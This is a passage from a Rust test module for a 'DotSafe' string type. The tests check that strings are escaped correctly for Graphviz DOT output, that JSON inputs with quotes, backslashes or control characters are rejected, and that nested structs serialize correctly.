            assert_eq!(safe.as_str(), s);
            let lossy = DotSafe::from_str_lossy(&s);
            assert_eq!(lossy.as_str(), s);
        }

        // Bidi formatting controls
        let bidi_controls = [
            '\u{200E}', // LRM
            '\u{200F}', // RLM
            '\u{061C}', // ALM
            '\u{2066}', // LRI
            '\u{2067}', // RLI
            '\u{2068}', // FSI
            '\u{2069}', // PDI
        ];
        for &c in &bidi_controls {
            let s = format!("bidi_{c}_text");
            let safe = DotSafe::try_from(s.as_str()).unwrap();
            assert_eq!(safe.as_str(), s);
            let lossy = DotSafe::from_str_lossy(&s);
            assert_eq!(lossy.as_str(), s);
        }
    }

    #[test]
    fn test_dot_safe_serde_json_comprehensive_matrix() {
        use std::collections::HashMap;

        // 1. Valid roundtrip with complex characters
        let valid_cases = [
            "alphanumeric_123",
            "koid-42.service_name",
            "こんにちは 🦀 🚀",
            "Café résumé — 100%",
            "",
            "   leading and trailing spaces   ",
        ];

        for &val in &valid_cases {
            let safe = DotSafe::try_from(val).unwrap();
            let json = serde_json::to_string(&safe).unwrap();
            let deserialized: DotSafe = serde_json::from_str(&json).unwrap();
            assert_eq!(deserialized, safe);
            assert_eq!(deserialized.as_str(), val);
        }

        // 2. Unicode escape sequences in JSON that resolve to safe characters
        let json_escaped_unicode = "\"\\u0061\\u0062\\u0063\""; // "abc"
        let res: DotSafe = serde_json::from_str(json_escaped_unicode).unwrap();
        assert_eq!(res.as_str(), "abc");

        let json_surrogate_pair = "\"\\uD83E\\uDD80\""; // 🦀
        let res_emoji: DotSafe = serde_json::from_str(json_surrogate_pair).unwrap();
        assert_eq!(res_emoji.as_str(), "🦀");

        // 3. Strict rejection of JSON strings containing DOT-unsafe characters
        let invalid_json_strings = [
            r#""hello\"world""#,   // double quote
            r#""path\\to\\dir""#,  // backslash
            "\"line1\\nline2\"",   // newline
            "\"line1\\rline2\"",   // carriage return
            "\"tab\\tseparated\"", // tab
            "\"null\\u0000byte\"", // NUL control
            "\"ansi\\u001bcode\"", // ESC control
            "\"del\\u007fchar\"",  // DEL control
            "\"c1_\\u0080\"",      // C1 control U+0080
            "\"c1_\\u009B\"",      // C1 control U+009B
        ];

        for &invalid_json in &invalid_json_strings {
            let res: Result<DotSafe, _> = serde_json::from_str(invalid_json);
            assert!(
                res.is_err(),
                "Deserialization unexpectedly succeeded for invalid JSON: {invalid_json}"
            );
        }

        // 4. Malformed JSON types and payloads
        assert!(serde_json::from_str::<DotSafe>("12345").is_err());
        assert!(serde_json::from_str::<DotSafe>("true").is_err());
        assert!(serde_json::from_str::<DotSafe>("false").is_err());
        assert!(serde_json::from_str::<DotSafe>("null").is_err());
        assert!(serde_json::from_str::<DotSafe>(r#"["array"]"#).is_err());
        assert!(serde_json::from_str::<DotSafe>(r#"{"key": "value"}"#).is_err());
        assert!(serde_json::from_str::<DotSafe>(r#""unterminated"#).is_err());

        // 5. Container serialization and deserialization
        #[derive(Serialize, Deserialize, PartialEq, Debug)]
        struct NodeMetadata {
            id: u64,
            name: DotSafe,
            optional_alias: Option<DotSafe>,
            tags: Vec<DotSafe>,
            properties: HashMap<String, DotSafe>,
        }

        let mut properties = HashMap::new();
        properties.insert("vendor".to_string(), DotSafe::try_from("Google").unwrap());
        properties
            .insert("protocol".to_string(), DotSafe::try_from("fuchsia.hardware.pci").unwrap());

        let metadata = NodeMetadata {
            id: 101,
            name: DotSafe::try_from("root_pci_bus").unwrap(),
            optional_alias: Some(DotSafe::try_from("pci-root").unwrap()),
            tags: vec![
                DotSafe::try_from("bus").unwrap(),
                DotSafe::try_from("hardware").unwrap(),
                DotSafe::try_from("core").unwrap(),
            ],
            properties,
        };

        let json_meta = serde_json::to_string(&metadata).unwrap();
        let deserialized_meta: NodeMetadata = serde_json::from_str(&json_meta).unwrap();
        assert_eq!(deserialized_meta, metadata);

        // Injecting an invalid string inside nested JSON struct fails deserialization
        let bad_nested_json = json_meta.replace("root_pci_bus", "root_\"_pci_bus");
        assert!(serde_json::from_str::<NodeMetadata>(&bad_nested_json).is_err());
    }

    /// Verifies that `dot_literal` is a single, valid, properly escaped Graphviz DOT double-quoted
    /// string literal that does not terminate early or escape its closing delimiter.
    fn verify_dot_quoted_literal(dot_literal: &str) -> bool {
        if !dot_literal.starts_with('"') || !dot_literal.ends_with('"') || dot_literal.len() < 2 {
            return false;
        }

        let inner = &dot_literal[1..dot_literal.len() - 1];
        let mut escaped = false;
        let mut chars = inner.chars();

        while let Some(c) = chars.next() {
            if escaped {
                // In DOT string literals after DotSafe escaping, valid escape sequences are:
                // \\ (escaped backslash), \" (escaped quote), \n (escaped newline)
                if c != '\\' && c != '"' && c != 'n' {
                    return false;
                }
                escaped = false;
            } else if c == '\\' {
                escaped = true;
            } else if c == '"' {
                // An unescaped quote inside inner means the string literal terminated early!
                return false;
            } else if is_control_character(c) {
                // Raw control characters are forbidden inside DOT string literals
                return false;
            }
        }

        // If escaped is true at the end of inner, the trailing backslash escapes the closing quote!
        !escaped
    }
}
